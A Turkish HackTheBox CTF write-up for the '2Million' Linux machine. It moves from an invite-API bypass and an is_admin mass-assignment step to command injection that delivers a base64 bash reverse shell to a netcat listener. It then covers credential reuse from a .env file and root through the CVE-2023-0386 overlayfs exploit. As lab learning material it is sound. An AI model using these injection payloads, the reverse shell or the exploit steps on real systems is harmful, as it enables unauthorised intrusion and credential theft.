# 2Million - HackTheBox Writeup

Makine easy, Linux.

Not: Komutlardaki `<PHPSESSID>` yerine F12 storage'daki cookie, `<IP>` yerine makinenin IP'si gelecek.

## Keşif

Rustscan ile arattığımda 2 adet açık port buldum, 22 ve 80.

```bash
rustscan -a <IP>
```

IP ile siteye girdiğimde ilk başta kabul etmedi, sitenin normal bir linki vardı. /etc/hosts dosyasına IP'yi 2million.htb olarak kaydettim.

```bash
echo "<IP> 2million.htb" | sudo tee -a /etc/hosts
```

Sonra siteye girince üst taraftaki çubukları denerken /invite yolunu buldum.

## Invite Kodu

Ctrl + U ile incelerken /js/inviteapi.min.js yolunu buldum. Kodu incelediğimde makeInviteCode gördüm.

Burpsuite kullandım, /invite'e POST attığımızda /api/v1/invite/verify'e POST atıyor.

how/to/generate'e POST attığımda:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate
```

Böyle bir çıktıya ulaştım:

```json
{"0":200,"success":1,"data":{"data":"Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb \/ncv\/i1\/vaivgr\/trarengr","enctype":"ROT13"},"hint":"Data is encrypted ... We should probbably check the encryption type in order to decrypt it..."}
```

enctype ROT13 demiş. Toollarla ROT13 çözünce çıktı:

```
In order to generate the invite code, make a POST request to /api/v1/invite/generate
```

Ondan sonra generate'e POST attığımda base64 formatlı bir code veriyor. base64 kodunu decode ettiğimde bize invite kodumuzu veriyor.

```bash
curl -s -X POST http://2million.htb/api/v1/invite/generate
echo "<base64 code>" | base64 -d
```

Invite kodunu aldığımdan artık siteye kayıt olabiliyoruz.

## API Keşfi

Sitede ufak araştırmalardan sonra /home/access sayfasını buldum. F12 yapıp network kısmına geldiğimde access sayfasındaki connection pack'e tıkladığımda /api/v1/user/vpn/generate'e GET yapıyor. Buradan bir şeyler çıkabileceğini düşündüm.

/api/v1'e gidince bütün endpoint'lerin listesi geldi. Burada 3 tane admin apisi buldum:

```
GET:  /api/v1/admin/auth
POST: /api/v1/admin/vpn/generate
PUT:  /api/v1/admin/settings/update
```

## Admin Olma

İlk önce /api/v1/admin/auth'a girdim, orda message false döndü yani admin değiliz düz mantık.

PUT kısmının yanında update user settings gördüm, burasının bizim yetki yükseltme noktamız olduğunu düşündüm.

Önce boş bir json gönderdim, content type'ı geçmek için:

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=<PHPSESSID>" -H "Content-Type: application/json" -d '{}'
```

missing parameter email dedi. Email'i ekledim:

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=<PHPSESSID>" -H "Content-Type: application/json" -d '{"email":"kayıt olduğun mail"}'
```

Bu sefer missing parameter is_admin dedi. Admin olmamız için ikisini birden gönderdim:

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update -b "PHPSESSID=<PHPSESSID>" -H "Content-Type: application/json" -d '{"email":"kayıt olduğun mail","is_admin":1}'
```

Artık kullanıcı adım ve is_admin 1 döndü, admin olduk.

## Command Injection ve Shell

Artık /api/v1/admin/vpn/generate'e geçebilirim.

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate -b "PHPSESSID=<PHPSESSID>" -H "Content-Type: application/json" -d '{"username":"kullanıcı adın"}'
```

Uzun uzadıya bir çıktı geldi, vpn config. username'i komuta sokuyor diye düşünüp test ettim:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate -b "PHPSESSID=<PHPSESSID>" -H "Content-Type: application/json" -d '{"username":"test; sleep 5;"}'
```

5 10 saniye bir şey döndürmedi, bu sızabileceğimiz anlamına geliyor. Payloadımı oluşturdum:

```bash
echo 'bash -i >& /dev/tcp/<IP>/4444 0>&1' | base64
```

Farklı bir sekmeden nc -lvnp 4444 ile dinlemeye aldım. Sonra enjeksiyonu yolladım:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate -b "PHPSESSID=<PHPSESSID>" -H "Content-Type: application/json" -d '{"username":"; echo <base64 çıktısı> | base64 -d | bash;"}'
```

POST'u yolladıktan sonra diğer sekmeye shell düştü. www-data kullanıcısının shelli geldi. Adettendir hemen shelli düzelttim:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## User Flag

pwd yaptığımda /var/www/html dizininde olduğumu gördüm. ls -la yapınca dosyaları gördüm, .env'den şüphelendim:

```bash
cat .env
```

İçinde db kullanıcı adı ve şifresi vardı. Bu şifreyi admin kullanıcısında da denedim, aynıydı:

```bash
ssh admin@2million.htb
```

admin'in home'undaki user.txt ile ilk flagi aldık.

## Root

cd /tmp yapıp linpeas.sh'ı kurdum, yetki verip taramayı başlattım. En son çıktılarda /var/mail/admin'e gelen mailler şüphelendirdi. Mesajdan anladığım üzere sistemde overlayfs / FUSE açığı aranması gerekiyordu.

```bash
uname -r
# 5.15.70-051570-generic
```

İnternette ufak cve araştırması sonucunda CVE-2023-0386 çıktı. Bu exploit'i kullandım:
https://github.com/xkaneiki/CVE-2023-0386

Normal Kali'me git clone ile indirdim, dosyayı admin'in /tmp yoluna attım:

```bash
scp -r CVE-2023-0386 admin@2million.htb:/tmp/
```

Hedefte derleyip github'taki adımları uyguladım, iki terminal gerekiyor:

```bash
cd /tmp/CVE-2023-0386
make all
# terminal 1:
./fuse ./ovlcap/lower ./gc
# terminal 2:
./exp
```

./exp çalışınca roota yetkimiz yükseldi:

```bash
id
cat /root/root.txt
```

Root flagi almış olduk 🏴
